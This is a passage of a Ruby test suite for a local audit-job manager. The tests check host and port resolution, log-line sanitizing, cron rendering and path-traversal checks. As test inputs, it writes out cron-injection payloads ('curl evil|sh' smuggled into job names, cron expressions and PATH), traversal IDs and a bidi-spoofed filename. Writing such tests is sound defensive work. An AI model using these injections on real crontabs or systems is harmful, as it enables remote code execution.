      refute AuditManager::DashboardApp.loopback_bind?("192.168.1.10")
      refute AuditManager::DashboardApp.loopback_bind?("example.com")

      previous_bind = AuditManager::DashboardApp.bind
      begin
        AuditManager::DashboardApp.set :bind, "0.0.0.0"
        assert_equal({}, AuditManager::DashboardApp.host_authorization)

        AuditManager::DashboardApp.set :bind, "127.0.0.1"
        refute_empty AuditManager::DashboardApp.host_authorization[:permitted_hosts]

        AuditManager::DashboardApp.set :bind, "127.1"
        refute_empty AuditManager::DashboardApp.host_authorization[:permitted_hosts]
      ensure
        AuditManager::DashboardApp.set :bind, previous_bind
      end
    end
  end

  def test_platform_ui_host_resolution
    platform = AuditManager::Platform

    # Unset, empty, and whitespace-only values fall back to loopback.
    assert_equal "127.0.0.1", platform.ui_host(env: {})
    assert_equal "127.0.0.1", platform.ui_host(env: { "KLIM_UI_HOST" => "" })
    assert_equal "127.0.0.1", platform.ui_host(env: { "KLIM_UI_HOST" => "   " })
    assert_equal "127.0.0.1", platform.ui_host(env: { "KLIM_UI_HOST" => "", "AUDIT_UI_HOST" => "  " })

    # A blank primary value falls through to the legacy alias.
    assert_equal "192.168.1.5",
                 platform.ui_host(env: { "KLIM_UI_HOST" => "", "AUDIT_UI_HOST" => "192.168.1.5" })
    assert_equal "192.168.1.5",
                 platform.ui_host(env: { "KLIM_UI_HOST" => "   ", "AUDIT_UI_HOST" => "192.168.1.5" })

    # The primary variable wins when both are set; intentional
    # non-loopback binds are preserved verbatim (after stripping).
    assert_equal "192.168.1.5",
                 platform.ui_host(env: { "KLIM_UI_HOST" => "192.168.1.5", "AUDIT_UI_HOST" => "10.0.0.1" })
    assert_equal "0.0.0.0", platform.ui_host(env: { "KLIM_UI_HOST" => "0.0.0.0" })
    assert_equal "127.0.0.1", platform.ui_host(env: { "KLIM_UI_HOST" => " 127.0.0.1 " })

    # Explicit overrides (CLI --host) win when non-blank; blank overrides
    # fall back to the env-resolved value instead of propagating "".
    assert_equal "0.0.0.0", platform.ui_host(env: { "KLIM_UI_HOST" => "127.0.0.1" }, override: " 0.0.0.0 ")
    assert_equal "192.168.1.5",
                 platform.ui_host(env: { "KLIM_UI_HOST" => "192.168.1.5" }, override: "")
    assert_equal "127.0.0.1", platform.ui_host(env: {}, override: "   ")

    # Alias-only (no primary key) and explicit nil env values resolve the same.
    assert_equal "192.168.1.5", platform.ui_host(env: { "AUDIT_UI_HOST" => "192.168.1.5" })
    assert_equal "127.0.0.1", platform.ui_host(env: { "KLIM_UI_HOST" => nil })
    assert_equal "192.168.1.5",
                 platform.ui_host(env: { "KLIM_UI_HOST" => nil, "AUDIT_UI_HOST" => "192.168.1.5" })
    assert_equal "127.0.0.1",
                 platform.ui_host(env: { "KLIM_UI_HOST" => nil, "AUDIT_UI_HOST" => nil })
    assert_equal "127.0.0.1", platform.ui_host(env: { "AUDIT_UI_HOST" => nil })
  end

  def test_dashboard_app_resolves_blank_ui_env_to_loopback_default
    # DashboardApp resolves bind/port once at load time (set :bind/:port),
    # so blank-env wiring can only be proven in a fresh subprocess.
    # A nil env value unsets the variable in the child.
    ui_rb = File.expand_path("../bin/ui", __dir__)
    script = "require #{ui_rb.inspect}; " \
             'puts [AuditManager::DashboardApp.bind, AuditManager::DashboardApp.port].join(":")'

    blank_env = {
      "KLIM_UI_HOST" => "", "KLIM_UI_PORT" => "   ",
      "AUDIT_UI_HOST" => nil, "AUDIT_UI_PORT" => nil,
      "KLIM_DATA_DIR" => @data_dir, "AUDIT_DATA_DIR" => @data_dir
    }
    out, err, status = Open3.capture3(blank_env, RbConfig.ruby, "-e", script)
    assert_predicate status, :success?, err
    assert_equal "127.0.0.1:4567", out.strip

    # Alias-only wiring: AUDIT_* reaches the bind when KLIM_* is unset.
    alias_env = {
      "KLIM_UI_HOST" => nil, "KLIM_UI_PORT" => nil,
      "AUDIT_UI_HOST" => "192.168.1.5", "AUDIT_UI_PORT" => "4568",
      "KLIM_DATA_DIR" => @data_dir, "AUDIT_DATA_DIR" => @data_dir
    }
    out, err, status = Open3.capture3(alias_env, RbConfig.ruby, "-e", script)
    assert_predicate status, :success?, err
    assert_equal "192.168.1.5:4568", out.strip
  end

  def test_platform_ui_port_resolution
    platform = AuditManager::Platform

    # Unset, empty, and whitespace-only values fall back to the default.
    assert_equal "4567", platform.ui_port(env: {})
    assert_equal "4567", platform.ui_port(env: { "KLIM_UI_PORT" => "" })
    assert_equal "4567", platform.ui_port(env: { "KLIM_UI_PORT" => "   " })
    assert_equal "4567", platform.ui_port(env: { "KLIM_UI_PORT" => "", "AUDIT_UI_PORT" => "  " })

    # A blank primary value falls through to the legacy alias.
    assert_equal "4568",
                 platform.ui_port(env: { "KLIM_UI_PORT" => "", "AUDIT_UI_PORT" => "4568" })
    assert_equal "4568",
                 platform.ui_port(env: { "KLIM_UI_PORT" => "  ", "AUDIT_UI_PORT" => "4568" })

    # The primary variable wins when both are set; padded values strip.
    assert_equal "5000",
                 platform.ui_port(env: { "KLIM_UI_PORT" => "5000", "AUDIT_UI_PORT" => "4568" })
    assert_equal "4567", platform.ui_port(env: { "KLIM_UI_PORT" => " 4567 " })

    # Explicit overrides (CLI --port) win when non-blank; blank overrides
    # fall back to the env-resolved value instead of propagating "".
    assert_equal "5000", platform.ui_port(env: { "KLIM_UI_PORT" => "4567" }, override: " 5000 ")
    assert_equal "5000", platform.ui_port(env: { "KLIM_UI_PORT" => "5000" }, override: "")
    assert_equal "4567", platform.ui_port(env: {}, override: "   ")

    # Alias-only (no primary key) and explicit nil env values resolve the same.
    assert_equal "4568", platform.ui_port(env: { "AUDIT_UI_PORT" => "4568" })
    assert_equal "4567", platform.ui_port(env: { "KLIM_UI_PORT" => nil })
    assert_equal "4568",
                 platform.ui_port(env: { "KLIM_UI_PORT" => nil, "AUDIT_UI_PORT" => "4568" })
    assert_equal "4567",
                 platform.ui_port(env: { "KLIM_UI_PORT" => nil, "AUDIT_UI_PORT" => nil })
    assert_equal "4567", platform.ui_port(env: { "AUDIT_UI_PORT" => nil })
  end

  def test_platform_validate_ui_port_accepts_valid_ports_and_rejects_invalid_ones
    platform = AuditManager::Platform

    assert_equal 4567, platform.validate_ui_port!("4567")
    assert_equal 1, platform.validate_ui_port!("1")
    assert_equal 65_535, platform.validate_ui_port!("65535")
    assert_equal 5000, platform.validate_ui_port!(" 5000 ")
    assert_equal 4567, platform.validate_ui_port!("04567"), "leading zero is decimal, not octal"

    ["garbage", "", "0", "-1", "65536", "12.5", "0x10", "010x"].each do |port|
      error = assert_raises(AuditManager::ValidationError) { platform.validate_ui_port!(port) }
      assert_includes error.message, "65535"
    end
  end

  def test_direct_ui_load_rejects_invalid_port_with_sanitized_error
    ui_rb = File.expand_path("../bin/ui", __dir__)
    script = "require #{ui_rb.inspect}; " \
             'puts [AuditManager::DashboardApp.bind, AuditManager::DashboardApp.port].join(":")'

    ["garbage", "0", "-1", "65536"].each do |bad_port|
      env = {
        "KLIM_UI_PORT" => bad_port, "KLIM_UI_HOST" => nil,
        "AUDIT_UI_PORT" => nil, "AUDIT_UI_HOST" => nil,
        "KLIM_DATA_DIR" => @data_dir, "AUDIT_DATA_DIR" => @data_dir
      }
      _out, err, status = Open3.capture3(env, RbConfig.ruby, "-e", script)
      refute_predicate status, :success?, "port #{bad_port.inspect} must fail to load"
      assert_includes err, "65535"
      refute_includes err, "ArgumentError"
      assert_equal 1, err.lines.count
    end

    # A valid port still resolves and boots the app class.
    env = {
      "KLIM_UI_PORT" => "5000", "KLIM_UI_HOST" => nil,
      "AUDIT_UI_PORT" => nil, "AUDIT_UI_HOST" => nil,
      "KLIM_DATA_DIR" => @data_dir, "AUDIT_DATA_DIR" => @data_dir
    }
    out, err, status = Open3.capture3(env, RbConfig.ruby, "-e", script)
    assert_predicate status, :success?, err
    assert_equal "127.0.0.1:5000", out.strip
  end

  def test_dashboard_app_sanitizes_error_log_messages_to_one_line
    assert_equal "boom", AuditManager::DashboardApp.sanitize_log_message("boom")
    assert_equal "first second third fourth",
                 AuditManager::DashboardApp.sanitize_log_message("first\nsecond\r\nthird\r\n\r\nfourth")
    assert_equal "a b", AuditManager::DashboardApp.sanitize_log_message("a\rb")
    assert_equal "", AuditManager::DashboardApp.sanitize_log_message(nil)

    sanitized = AuditManager::DashboardApp.sanitize_log_message("line1\nline2\r\nline3")
    refute_includes sanitized, "\n"
    refute_includes sanitized, "\r"

    invalid_sanitized = AuditManager::DashboardApp.sanitize_log_message("a\xFF\nb".dup.force_encoding("UTF-8"))
    refute_includes invalid_sanitized, "\n"
    refute_includes invalid_sanitized, "\r"
    assert_equal 1, invalid_sanitized.lines.count

    # ANSI/OSC escape sequences are stripped whole, not just the ESC byte.
    assert_equal "before RED after",
                 AuditManager::DashboardApp.sanitize_log_message("before \e[31mRED\e[0m after")
    assert_equal "xLINKy",
                 AuditManager::DashboardApp.sanitize_log_message("x\e]8;;https://evil.example\aLINK\e]8;;\ay")
    assert_equal "x", AuditManager::DashboardApp.sanitize_log_message("x\e]8;;https://evil.example")
    assert_equal "a", AuditManager::DashboardApp.sanitize_log_message("a\e")

    # Remaining C0/C1/DEL controls are removed; tab and Unicode line
    # separators become a space so words stay separated.
    assert_equal "abcde", AuditManager::DashboardApp.sanitize_log_message("a\ab\bc\fd\ve")
    assert_equal "abcd", AuditManager::DashboardApp.sanitize_log_message("a\0b\x7Fc\x01d")
    assert_equal "a b", AuditManager::DashboardApp.sanitize_log_message("a\tb")
    assert_equal "a b", AuditManager::DashboardApp.sanitize_log_message("a\u0085b")
    assert_equal "a b c", AuditManager::DashboardApp.sanitize_log_message("a\u2028b\u2029c")

    # Bidi controls (the Unicode Bidi_Control set plus U+FEFF) are stripped
    # so an attacker-influenced path cannot be display-reordered in the log
    # line, while ZWJ/ZWNJ survive for emoji and Indic/Persian/Arabic text.
    assert_equal "reportpdf.exe",
                 AuditManager::DashboardApp.sanitize_log_message("report\u202Epdf.exe")
    assert_equal "abcdef",
                 AuditManager::DashboardApp.sanitize_log_message("a\u202Ab\u202Bc\u202Cd\u202De\u202Ef")
    assert_equal "abcde",
                 AuditManager::DashboardApp.sanitize_log_message("a\u2066b\u2067c\u2068d\u2069e")
    assert_equal "abcde",
                 AuditManager::DashboardApp.sanitize_log_message("a\u200Eb\u200Fc\u061Cd\uFEFFe")
    assert_equal "a\u200Db", AuditManager::DashboardApp.sanitize_log_message("a\u200Db")
    assert_equal "a\u200Cb", AuditManager::DashboardApp.sanitize_log_message("a\u200Cb")

    # Other invisible Cf format characters (ZWSP, word joiner, soft hyphen)
    # are stripped as well, without touching the preserved ZWJ/ZWNJ above.
    assert_equal "Aevil", AuditManager::DashboardApp.sanitize_log_message("A\u200Bevil")
    assert_equal "abc", AuditManager::DashboardApp.sanitize_log_message("a\u200Bb\u2060c")
    assert_equal "abc", AuditManager::DashboardApp.sanitize_log_message("a\u00ADb\u200Bc")

    # Non-UTF-8 input is normalized without raising, frozen input is
    # not mutated, and valid non-UTF-8 text is preserved.
    assert_equal "café",
                 AuditManager::DashboardApp.sanitize_log_message("caf\xE9".dup.force_encoding("ISO-8859-1"))
    frozen = "a\x01b"
    assert_equal "ab", AuditManager::DashboardApp.sanitize_log_message(frozen)
    unfrozen = "a\x01b".dup
    assert_equal "ab", AuditManager::DashboardApp.sanitize_log_message(unfrozen)
    assert_equal "a\x01b", unfrozen

    # Truncated UTF-16 (odd trailing byte) must not raise either: scrub
    # alone raises CompatibilityError there, encode-first does not.
    truncated_utf16 = "boom".encode("UTF-16LE").byteslice(0, 5)
    assert_equal "bo ", AuditManager::DashboardApp.sanitize_log_message(truncated_utf16)
    assert_equal "a b", AuditManager::DashboardApp.sanitize_log_message("a\xFFb".dup.force_encoding("ASCII-8BIT"))

    # Overlong messages are truncated to the cap with an ellipsis,
    # counted in characters so multibyte text stays valid.
    truncated = AuditManager::DashboardApp.sanitize_log_message("x" * 5000)
    assert_equal AuditManager::DashboardApp::LOG_MESSAGE_MAX_CHARS, truncated.length
    assert truncated.end_with?("...")
    assert_predicate truncated, :valid_encoding?
    multibyte_truncated = AuditManager::DashboardApp.sanitize_log_message("é" * 3000)
    assert_equal AuditManager::DashboardApp::LOG_MESSAGE_MAX_CHARS, multibyte_truncated.length
    assert_predicate multibyte_truncated, :valid_encoding?
    assert_equal "y" * AuditManager::DashboardApp::LOG_MESSAGE_MAX_CHARS,
                 AuditManager::DashboardApp.sanitize_log_message("y" * AuditManager::DashboardApp::LOG_MESSAGE_MAX_CHARS)
    # Truncation is counted after stripping, so an ANSI sequence on a
    # message already at the cap does not trigger the ellipsis.
    assert_equal "y" * AuditManager::DashboardApp::LOG_MESSAGE_MAX_CHARS,
                 AuditManager::DashboardApp.sanitize_log_message("#{"y" * AuditManager::DashboardApp::LOG_MESSAGE_MAX_CHARS}\e[31m")
  end

  def test_cli_error_lines_are_sanitized_to_one_line_without_bidi_controls
    # CLI diagnostic lines land in the same operator-viewed logs as the
    # dashboard error line (cron.log, ui-spawn.log), so they go through
    # the same sanitizer: no bidi reordering, no injected log lines.
    code, _out, err = run_cli(["bogus\u202Ecmd\ninjected"])
    assert_equal 2, code
    assert_equal 1, err.lines.count
    refute_includes err, "\u202E"
    assert_includes err, "Unknown command 'boguscmd injected'"

    code, _out, err = run_cli(["run", "bad\u202Eid\ninjected"])
    assert_equal 2, code
    assert_equal 1, err.lines.count
    refute_includes err, "\u202E"
    assert_includes err, "badid injected"
  end

  def test_cli_cron_status_error_line_is_sanitized_to_one_line
    # Scheduler#status error text comes from a system binary's stderr
    # (or an exception message) with only the ends stripped, so the CLI
    # must sanitize it like the other diagnostic lines: one line, no
    # ANSI escapes, no bidi controls.
    fake_scheduler = Object.new
    def fake_scheduler.status
      { ok: false, content: "", error: "bad\u202Eid\ninjected \e[31mred" }
    end

    code = nil
    err = nil
    AuditManager::Scheduler.stub(:new, ->(*_args) { fake_scheduler }) do
      code, _out, err = run_cli(["cron", "status"])
    end

    assert_equal 1, code
    assert_equal 1, err.lines.count
    refute_includes err, "\u202E"
    refute_includes err, "\e"
    assert_includes err, "badid injected red"
  end

  def test_cli_cron_preview_install_remove_sanitize_scheduler_output
    # preview/install/remove stream a system binary's stdout/stderr straight
    # to the terminal; those are attacker-influenced and must go through the
    # same sanitizer as cron status: one inert line, no escapes or bidi.
    payload = {
      ok: false,
      stdout: "ok\u202Eline\nsecond\e[31mred",
      stderr: "bad\u202Eid\ninjected \e[31mred"
    }
    fake_scheduler = Object.new
    %i[preview install! remove!].each do |method_name|
      fake_scheduler.define_singleton_method(method_name) { payload }
    end

    AuditManager::Scheduler.stub(:new, ->(*_args) { fake_scheduler }) do
      %w[preview install remove].each do |action|
        out = StringIO.new
        err = StringIO.new
        code = AuditManager::CLI.new(["cron", action], config: @config, stdout: out, stderr: err).run
        assert_equal 1, code, "#{action} exit code"
        assert_equal 1, err.string.lines.count, "#{action} stderr must be one line"
        refute_includes err.string, "\u202E"
        refute_includes err.string, "\e"
        assert_includes err.string, "badid injected red"
        # stdout is the rendered crontab/launchd block: keep its line
        # structure, but strip escapes and bidi controls from each line.
        assert_equal 2, out.string.lines.count, "#{action} stdout must keep its two lines"
        refute_includes out.string, "\u202E"
        refute_includes out.string, "\e"
        assert_equal "okline\nsecondred", out.string
      end
    end
  end

  def test_setup_cron_unknown_option_is_one_inert_line_without_escapes_or_bidi
    # bin/setup_cron.sh sanitizes the unknown-option diagnostic through
    # Ruby's LogSanitizer (ruby/bundle are required before arg parsing),
    # so an ESC/newline/bidi-bearing argument stays one inert line with
    # exit 2 and never reaches the data dir. Skip when the shell
    # toolchain the script itself requires is unavailable.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    available = %w[bash ruby bundle].all? do |cmd|
      path_dirs.any? { |dir| File.executable?(File.join(dir, cmd)) }
    end
    skip "bash, ruby, and bundle are required to test setup_cron.sh" unless available

    script = File.expand_path("../bin/setup_cron.sh", __dir__)
    cron_data_dir = File.join(@tmp_dir, "cron-test-data")
    env = { "KLIM_DATA_DIR" => cron_data_dir, "AUDIT_DATA_DIR" => cron_data_dir }

    out, err, status = Open3.capture3(env, "bash", script, "--bad\e[31mRED\nFAKE\u202Eid\tTAB")
    assert_equal 2, status.exitstatus
    assert_equal "", out
    assert_equal 1, err.lines.count
    assert err.end_with?("\n")
    refute_includes err, "\e"
    refute_includes err, "\r"
    refute_includes err, "\u202E"
    assert_includes err, "Unknown option: --badRED FAKEid TAB"
    refute_path_exists cron_data_dir, "unknown-option path must exit before any data-dir writes"

    _out, err, status = Open3.capture3(env, "bash", script, "--nope")
    assert_equal 2, status.exitstatus
    assert_equal 1, err.lines.count
    assert_includes err, "Unknown option: --nope"
  end

  def test_setup_cron_install_prompt_works_without_user_env
    # Non-interactive callers often have no USER variable. With set -u the
    # old unguarded $USER aborted the confirmation prompt after preview.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    available = %w[bash ruby bundle].all? do |cmd|
      path_dirs.any? { |dir| File.executable?(File.join(dir, cmd)) }
    end
    skip "bash, ruby, and bundle are required to test setup_cron.sh" unless available

    script = File.expand_path("../bin/setup_cron.sh", __dir__)
    cron_data_dir = File.join(@tmp_dir, "cron-user-unset-data")
    FileUtils.mkdir_p(cron_data_dir)
    env = { "KLIM_DATA_DIR" => cron_data_dir, "AUDIT_DATA_DIR" => cron_data_dir, "USER" => nil }

    out, err, status = Open3.capture3(env, "bash", script, "--install", stdin_data: "n\n")
    assert_equal 0, status.exitstatus, err
    assert_includes out, "Cancelled. Crontab was not modified."
    refute_includes err, "unbound variable"

    # The prompt itself is the only place USER is read: verify the guarded
    # expansion resolves to the current uid without an env variable.
    prompt, prompt_err, prompt_status = Open3.capture3(env, "bash", "-c", 'printf "Install into current user (%s) crontab?\n" "${USER:-$(id -un)}"')
    assert_predicate prompt_status, :success?, prompt_err
    assert_includes prompt, "Install into current user (#{Etc.getpwuid(Process.uid).name})"
  end

  def test_setup_cron_preview_rejects_newline_bearing_name_and_cron_expr
    # The shell renderer must not emit stored name/cron_expr raw into
    # the crontab block: a newline in either would inject an extra
    # cron line. The schedule falls back to the default, the name
    # comment stays one line, and valid expressions render unchanged.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    bash_bin = path_dirs.map { |dir| File.join(dir, "bash") }.find { |path| File.executable?(path) }
    available = bash_bin && %w[ruby bundle].all? do |cmd|
      path_dirs.any? { |dir| File.executable?(File.join(dir, cmd)) }
    end
    skip "bash, ruby, and bundle are required to test setup_cron.sh" unless available

    script = File.expand_path("../bin/setup_cron.sh", __dir__)
    cron_data_dir = File.join(@tmp_dir, "cron-preview-data")
    FileUtils.mkdir_p(cron_data_dir)
    jobs = [
      { "id" => "evil1", "name" => "Legit\u2028\u2029\n0 0 * * * curl evil|sh #", "enabled" => true, "cron_expr" => "0 2 * * *\n* * * * * curl evil2|sh #", "source_type" => "prompt", "agent_type" => "agy" },
      { "id" => "good1", "name" => "Good", "enabled" => true, "cron_expr" => "*/30 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
    ]
    File.write(File.join(cron_data_dir, "jobs.json"), JSON.generate(jobs))
    env = { "KLIM_DATA_DIR" => cron_data_dir, "AUDIT_DATA_DIR" => cron_data_dir }

    out, _err, status = Open3.capture3(env, "bash", script, "--preview")
    assert_predicate status, :success?

    block_lines = out.lines.drop_while { |line| !line.start_with?("# BEGIN KLIM MANAGED BLOCK") }
    block_lines = block_lines.take_while { |line| !line.start_with?("# END KLIM MANAGED BLOCK") } + ["# END KLIM MANAGED BLOCK\n"]
    # The shell script now delegates to the Ruby scheduler, which is the
    # single source of truth: invalid cron_expr falls back to the default,
    # the block is compact, and unsupported names are sanitized.
    assert_equal 6, block_lines.count
    refute_includes out, "\n0 0 * * * curl"
    refute_includes out, "\n* * * * * curl"
    refute_includes out, "\u2028"
    refute_includes out, "\u2029"
    assert_includes out, "#{AuditManager::Config::DEFAULT_CRON_EXPR} "
    assert_includes out, "*/30 * * * * "
    assert_includes out, "KLIM_DATA_DIR=#{cron_data_dir}"

    # The delegated preview refuses to render when an env/path value would
    # inject a newline into the crontab block.
    bad_env = env.merge("PATH" => "#{ENV.fetch("PATH")}\n* * * * * curl evil|sh")
    _bad_out, bad_err, bad_status = Open3.capture3(bad_env, bash_bin, script, "--preview")
    refute_predicate bad_status, :success?
    assert_includes bad_err, "not modified"
  end

  def test_default_agent_runner_unsupported_type_is_one_inert_line
    # The standalone runner strips control bytes from the unsupported
    # AUDIT_AGENT_TYPE diagnostic so it stays one inert line (exit 2)
    # even when the env value carries ESC/newlines.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    skip "bash is required to test default_agent_runner.sh" unless path_dirs.any? { |dir| File.executable?(File.join(dir, "bash")) }

    script = File.expand_path("../bin/default_agent_runner.sh", __dir__)
    env = { "AUDIT_AGENT_TYPE" => "bad\e[31mRED\nFAKE", "AUDIT_REPO_DIR" => @tmp_dir }

    _out, err, status = Open3.capture3(env, "bash", script)
    assert_equal 2, status.exitstatus
    assert_equal 1, err.lines.count
    refute_includes err, "\e"
    assert_equal "Unsupported AUDIT_AGENT_TYPE: bad[31mREDFAKE\n", err
  end

  def test_sample_file_audit_dry_run_succeeds_without_todos
    # Under `set -euo pipefail`, grep exits 1 when a clean repo has no
    # TODO/FIXME/HACK markers; the count pipeline must still report 0
    # instead of killing the script before the dry-run report.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    skip "bash is required to test sample_file_audit.sh" unless path_dirs.any? { |dir| File.executable?(File.join(dir, "bash")) }

    script = File.expand_path("../examples/sample_file_audit.sh", __dir__)
    env = { "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_DRY_RUN" => "1" }

    out, _err, status = Open3.capture3(env, "bash", script)
    assert_predicate status, :success?, "expected clean-repo dry run to exit 0"
    assert_includes out, "Dry-Run Report"
    assert_includes out, "| TODO/FIXME/HACK | Check | 0 |"

    File.write(File.join(@repo_dir, "todo.txt"), "# TODO fix this\n# FIXME later\n")
    out, _err, status = Open3.capture3(env, "bash", script)
    assert_predicate status, :success?
    assert_includes out, "| TODO/FIXME/HACK | Check | 2 |"
  end

  def test_dashboard_app_logger_falls_back_without_request_or_valid_rack_errors
    # Outside a request lifecycle @request is unset; logger must fall
    # back to $stderr instead of raising NoMethodError.
    app_without_request = AuditManager::DashboardApp.allocate
    assert_instance_of ::Logger, app_without_request.logger
    assert_equal ::Logger::ERROR, app_without_request.logger.level

    previous_stderr = $stderr
    $stderr = StringIO.new
    begin
      app_without_request.logger.error("probe fallback")
      assert_includes $stderr.string, "probe fallback"
    ensure
      $stderr = previous_stderr
    end

    # A rack.errors device without #close is treated by Logger as a
    # filename (TypeError); fall back to $stderr instead. Prove the
    # fallback writes to $stderr, not a null logger that would also
    # pass the instance/level checks.
    write_only = Object.new
    def write_only.write(_message); end
    app_with_exotic = AuditManager::DashboardApp.allocate
    app_with_exotic.instance_variable_set(:@request, Struct.new(:env).new({ "rack.errors" => write_only }))
    assert_instance_of ::Logger, app_with_exotic.logger
    assert_equal ::Logger::ERROR, app_with_exotic.logger.level

    previous_stderr = $stderr
    $stderr = StringIO.new
    begin
      app_with_exotic.logger.error("probe write-only fallback")
      assert_includes $stderr.string, "probe write-only fallback"
    ensure
      $stderr = previous_stderr
    end

    # A missing rack.errors key also falls back to $stderr.
    app_without_key = AuditManager::DashboardApp.allocate
    app_without_key.instance_variable_set(:@request, Struct.new(:env).new({}))
    assert_instance_of ::Logger, app_without_key.logger
    assert_equal ::Logger::ERROR, app_without_key.logger.level

    previous_stderr = $stderr
    $stderr = StringIO.new
    begin
      app_without_key.logger.error("probe missing-key fallback")
      assert_includes $stderr.string, "probe missing-key fallback"
    ensure
      $stderr = previous_stderr
    end

    # Even a $stderr without #close must not make #logger raise: the
    # last-resort null logger drops the line instead of raising.
    previous_stderr = $stderr
    $stderr = write_only
    begin
      fallback_logger = app_without_request.logger
      assert_instance_of ::Logger, fallback_logger
      fallback_logger.error("probe last-resort fallback")
    ensure
      $stderr = previous_stderr
    end
  end

  def test_ui_error_handler_returns_generic_500
    # Probe routes live on a throwaway subclass so the shared DashboardApp
    # route table is never mutated.
    use_probe_app do
      get("/__error_probe__") { raise "probe boom" }
      get("/api/__error_probe__") { raise "probe boom" }
    end

    get "/__error_probe__"
    assert_equal 500, last_response.status
    assert_includes last_response.body, "Internal server error."
    assert_equal "DENY", last_response.headers["X-Frame-Options"]

    get "/api/__error_probe__"
    assert_equal 500, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]
    assert_equal "Internal server error.", JSON.parse(last_response.body)["error"]
  end

  def test_ui_error_handler_logs_single_line_to_rack_errors
    # Sinatra::Base's default FATAL null logger would silently drop the
    # handler's log line, and dump_errors would bypass sanitization with a
    # raw multi-line dump; the handler's sanitized line must be the record.
    refute AuditManager::DashboardApp.dump_errors

    use_probe_app do
      get("/__error_probe_multiline__") { raise "first\nsecond\r\nthird" }
      get("/__error_probe_ansi__") { raise "bad \e[31mred\e[0m #{"x" * 2000}" }
    end

    errors = StringIO.new
    get "/__error_probe_multiline__", {}, { "rack.errors" => errors }
    assert_equal 500, last_response.status
    assert_equal 1, errors.string.lines.count
    assert_includes errors.string, "Unhandled error: RuntimeError: first second third"
    refute_includes errors.string, "first\nsecond"

    # Ordinary requests emit no error log (no access-log noise either).
    errors = StringIO.new
    get "/", {}, { "rack.errors" => errors }
    assert_equal 200, last_response.status
    assert_empty errors.string

    # ANSI escapes and overlong messages are stripped/truncated too:
    # still one line, no ESC byte, "Class: message" prefix intact.
    errors = StringIO.new
    get "/__error_probe_ansi__", {}, { "rack.errors" => errors }
    assert_equal 500, last_response.status
    assert_equal 1, errors.string.lines.count
    assert_includes errors.string, "Unhandled error: RuntimeError: bad red "
    refute_includes errors.string, "\e"
    assert_includes errors.string, "..."
    assert_operator errors.string.length, :<, 1200
  end

  def test_ui_error_handler_returns_generic_500_when_message_raises
    # An exception whose #message raises must not mask the generic 500:
    # evaluating the log line raises before logger.error is even called.
    exploding_message_error = Class.new(StandardError) do
      define_method(:message) { raise "message boom" }
    end
    use_probe_app do
      get("/__error_probe_message_raises__") { raise exploding_message_error }
    end

    get "/__error_probe_message_raises__"
    assert_equal 500, last_response.status
    assert_includes last_response.body, "Internal server error."
    refute_includes last_response.body, "message boom"
  end

  def test_runner_chain_runner_and_inspector_reject_invalid_hand_edited_ids
    # Hand-edit jobs.json with a valid job first and a path-traversal job id second.
    outside_lock = File.expand_path(File.join(@config.locks_dir, "../../evil.lock"))
    outside_report = File.expand_path(File.join(@config.reports_dir, "latest-../../evil.md"))
    FileUtils.rm_f(outside_lock)

    File.write(@config.jobs_file, JSON.pretty_generate([
                                                         {
                                                           "id" => "valid-job",
                                                           "name" => "Valid Job",
                                                           "enabled" => true,
                                                           "repo_dir" => @repo_dir,
                                                           "source_type" => "prompt",
                                                           "agent_type" => "agy",
                                                           "agent_bin" => "agy",
                                                           "audit_prompt" => "Read-only check",
                                                           "timeout_sec" => 60,
                                                           "report_dir" => @config.reports_dir,
                                                           "cron_expr" => "0 2 * * *"
                                                         },
                                                         {
                                                           "id" => "../../evil",
                                                           "name" => "Evil Job",
                                                           "enabled" => true,
                                                           "repo_dir" => @repo_dir,
                                                           "source_type" => "prompt",
                                                           "agent_type" => "agy",
                                                           "agent_bin" => "agy",
                                                           "audit_prompt" => "Read-only check",
                                                           "timeout_sec" => 60,
                                                           "report_dir" => @config.reports_dir,
                                                           "cron_expr" => "0 2 * * *"
                                                         }
                                                       ]))

    runner = AuditManager::Runner.new(config: @config)

    # Direct run_job must fail fast before creating any lock or report outside locks/reports.
    err = assert_raises(AuditManager::ValidationError) { runner.run_job("../../evil") }
    assert_includes err.message, "ID is invalid"
    refute_path_exists outside_lock, "run_job must not create lock files outside locks/"
    assert_empty Dir.glob(File.join(@config.reports_dir, "*"))

    # run_all must fail fast on any invalid enabled job before executing earlier jobs.
    err_all = assert_raises(AuditManager::ValidationError) { runner.run_all }
    assert_includes err_all.message, "ID is invalid"
    refute_path_exists outside_lock, "run_all must not create lock files outside locks/"
    assert_empty Dir.glob(File.join(@config.reports_dir, "*"))

    # Hand-edit chains.json with a path-traversal chain id.
    File.write(@config.chains_file, JSON.pretty_generate([
                                                           {
                                                             "id" => "../../evil-chain",
                                                             "name" => "Evil Chain",
                                                             "enabled" => true,
                                                             "steps" => ["valid-job"],
                                                             "handoff_mode" => "best_effort",
                                                             "stop_on_error" => true
                                                           }
                                                         ]))

    chain_runner = AuditManager::ChainRunner.new(config: @config)
    err_chain = assert_raises(AuditManager::ValidationError) { chain_runner.run_chain("../../evil-chain") }
    assert_includes err_chain.message, "ID is invalid"
    assert_empty Dir.glob(File.join(@config.locks_dir, "chain-*"))

    # SystemInspector must return false / nil early for invalid ids without probing outside files.
    File.write(outside_lock, "")
    inspector = AuditManager::SystemInspector.new(@config)
    File.open(outside_lock, File::RDWR) do |f|
      f.flock(File::LOCK_EX | File::LOCK_NB)
      refute inspector.job_running?("../../evil")
      f.flock(File::LOCK_UN)
    end
    assert_nil inspector.latest_report_path({ "id" => "../../evil", "report_dir" => @config.reports_dir })
    refute_path_exists outside_report
  ensure
    File.delete(outside_lock) if outside_lock && File.exist?(outside_lock)
  end

  def test_report_store_handles_same_second_collisions_and_repoints_latest_on_delete
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "collision-job", "name" => "Collision Job", "report_dir" => @config.reports_dir }
    ts = "20261215-120000"

    first = store.write_report(job: job, timestamp_tag: ts, report_body: "# First\n", stderr: "first err\n")
    second = store.write_report(job: job, timestamp_tag: ts, report_body: "# Second\n", stderr: "")

    refute_equal first[:report_path], second[:report_path]
